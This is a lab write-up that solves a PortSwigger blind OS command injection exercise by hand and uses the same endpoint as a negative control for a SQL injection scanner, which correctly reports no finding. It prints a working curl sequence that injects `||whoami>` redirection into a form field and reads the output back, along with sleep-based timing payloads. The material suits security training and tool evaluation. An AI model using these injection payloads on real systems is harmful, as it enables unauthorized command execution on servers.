# LAB-29 — PortSwigger Web Security Academy, blind OS command injection with output redirection

**Target** `https://0a73005b0481f4ac80a56cd600d8006b.web-security-academy.net/`, `POST /feedback/submit`
**Lab** "Blind OS command injection with output redirection"
**Objective** — "The application executes a shell command containing the user-supplied
details. The output from the command is not returned in the response. However, you can use
output redirection to capture the output from the command. There is a writable folder at
`/var/www/images/` […] To solve the lab, execute the `whoami` command and retrieve the
output."
**Transcript** [`../transcripts/LAB-29-portswigger-blind-os-command-injection.txt`](../transcripts/LAB-29-portswigger-blind-os-command-injection.txt)
**Instance** ephemeral.

**This is not a SQL injection lab, and sqlex does not solve it.** It is in the set for the
opposite reason: it is the first target here that is genuinely, trivially exploitable by
*another* class, and it is therefore the honest test of what sqlex says when the bug in
front of it is not the bug it looks for. The answer is nothing — 483 requests, no finding,
no hedge — which is the result a tool should produce and the one that costs the most to get
right.

The lab itself was solved by hand, in three requests.

## The vulnerability

The feedback form posts to `/feedback/submit`, and the submitted details are pasted into a
shell command. Nothing about that is visible in the response: a valid submission returns
`200` with a two-byte body, `{}`, whatever the fields contain.

```
valid csrf, ordinary values     200   {}
invalid csrf                    400
```

The `email` field breaks out of the command with `||`. Redirect the output of the injected
command into the image folder the catalogue serves from, then ask for it as an image:

```sh
# 1. token + session
CSRF=$(curl -s -c jar.txt "$B/feedback" | grep -oP 'name="csrf" value="\K[^"]+')

# 2. inject: whoami, redirected into the writable image folder
curl -s -b jar.txt "$B/feedback/submit" \
  --data-urlencode "csrf=$CSRF" \
  --data-urlencode "name=tester" \
  --data-urlencode "email=x||whoami>/var/www/images/sqlex-poc.txt||" \
  --data-urlencode "subject=hi" \
  --data-urlencode "message=hi"

# 3. read it back through the image loader
curl -s "$B/image?filename=sqlex-poc.txt"
```

```
peter-sud6So
```

Lab status afterwards: `widgetcontainer-lab-status is-solved`, "Congratulations, you solved
the lab".

The command injection is confirmed independently by timing, which also shows what the field
really is:

| `email` value | code | time |
| --- | --- | --- |
| `t@x.com` | 200 | 0.56 s |
| `x\|\|sleep 5\|\|` | 200 | **5.61 s** |
| `x' AND 1=(SELECT 1 FROM PG_SLEEP(5))--` | **500** | 0.58 s |

The shell sleeps. The SQL payload does not — it makes the *shell command* fail, and the
application answers `500 "Could not save"` immediately.

## What sqlex did

Pointed at the same parameter, with a valid session and a valid (reusable) CSRF token, so
every request was genuinely processed rather than bounced at the token check:

```sh
sqlex -u "https://…/feedback/submit" \
      -d "csrf=$CSRF&name=tester&email=test@x.com&subject=hi&message=hi" \
      --cookie "session=$SESS" -b --flush-session --threads 1 --test-parameter email
```

```
[INFO] testing 'POST' parameter 'email'
[WARNING] parameter 'email' does not appear to be injectable

[CRITICAL] no injectable parameters found

[STATS] 483 requests in 347.0s
```

Correct, and not trivially so. Two of the traps this endpoint sets are exactly the ones
earlier labs in this set taught sqlex to survive:

**The 500 is not evidence.** `x' AND 1=(SELECT 1 FROM PG_SLEEP(5))--` produces a `500` and
a short error body, and a quoted payload produces the same. A scanner whose error-based
rule is "the injected payload changed the status to 500" flags this endpoint as
error-based SQL injection with a straight face. sqlex needs a DBMS error pattern or its
marker in delimited form (`r0oth3x49~…~END`) before it will call an error a finding — the
rule added as [defect 23](../FIXES.md) after LAB-26 reported Microsoft SQL Server off a
PostgreSQL parse error. Here the body is `"Could not save"` and the marker payload comes
back with no marker in it, so nothing fires.

**The blindness is not a boolean channel.** Every response is `200 {}` — identical length,
identical content, no reflection. There is no page-similarity signal to over-read, so the
boolean phase has nothing to latch onto, and nothing is what it reports.

**The delay is real but does not scale with the payload.** This is the interesting one.
`||sleep 5||` in the field genuinely delays the response, so *something* injectable is
there. sqlex never sends that payload — its time vectors are SQL (`PG_SLEEP`, `SLEEP`,
`WAITFOR DELAY`, `DBMS_PIPE.RECEIVE_MESSAGE`) — and its SQL time payloads make the shell
command fail fast instead of sleeping. Had one of them accidentally delayed, the
confirmation described in [LAB-27](LAB-27.md) would still have required the delay to scale
with the number in the payload before reporting it.

## Why this lab is in the set

Every other writeup here measures what the tool finds. This one measures what it declines
to find, on a target that is unambiguously vulnerable — the case where a false positive
would be most understandable and least defensible. A clean `no injectable parameters found`
against a genuinely exploitable endpoint is worth as much as a dump, and it is only
believable because the lab shows, in the same document, that the endpoint really is
exploitable.

It also marks the tool's boundary plainly: **sqlex is a SQL injection tool.** It has no OS
command injection technique, and a clean result from it says "no SQL injection was found
here", never "this endpoint is safe". Covering this class would be a new feature — a
command-injection payload set, `||`/`;`/backtick/`$( )` breakout forms, an out-of-band and
a timing oracle, and output redirection for retrieval — not a bug fix, and it is not in the
tree.

**No code changed for this lab, and no defect was found.**

## Cost

| Step | Requests | Wall time |
| --- | --- | --- |
| Manual solve (token, inject, retrieve) | 3 | ~2 s |
| sqlex against the same parameter (negative control) | 483 | 347.0 s |
